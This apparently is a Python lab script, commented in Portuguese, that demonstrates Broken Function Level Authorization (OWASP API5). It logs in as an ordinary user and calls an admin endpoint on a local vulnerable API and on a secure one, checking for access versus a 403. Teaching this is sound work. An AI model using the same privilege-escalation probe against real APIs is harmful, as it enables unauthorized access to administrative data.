"""
Ataque 4: Broken Function Level Authorization (API5)
-----------------------------------------------------
Demonstra que um usuário comum consegue acessar uma função administrativa
na API vulnerável, mas recebe acesso negado na API segura.
"""
import os

import requests

API_PORT = os.environ.get("API_PORT", "5000")
if API_PORT not in {"5000", "5001"}:
    raise SystemExit("API_PORT deve ser 5000 ou 5001; o alvo é restrito ao laboratório local.")
BASE_URL = f"http://127.0.0.1:{API_PORT}"
BOB_PASSWORD = os.environ.get("API_PASSWORD", "123456")


def main():
    print("[*] Autenticando como usuário comum 'bob'...")
    login_response = requests.post(
        f"{BASE_URL}/api/login",
        json={"username": "bob", "password": BOB_PASSWORD},
    )
    login_response.raise_for_status()
    token = login_response.json()["token"]

    print("[*] Tentando acessar a função administrativa /api/admin/users...")
    response = requests.get(
        f"{BASE_URL}/api/admin/users",
        headers={"Authorization": f"Bearer {token}"},
    )
    print(f"    resposta: HTTP {response.status_code} {response.json()}")

    if response.ok:
        print("[!] BFLA confirmada: um usuário comum acessou uma função de admin.")
    elif response.status_code == 403:
        print("[*] Resultado: a API bloqueou o usuário sem papel de admin.")
    else:
        print("[*] Resultado: a resposta não confirmou acesso administrativo.")


if __name__ == "__main__":
    main()
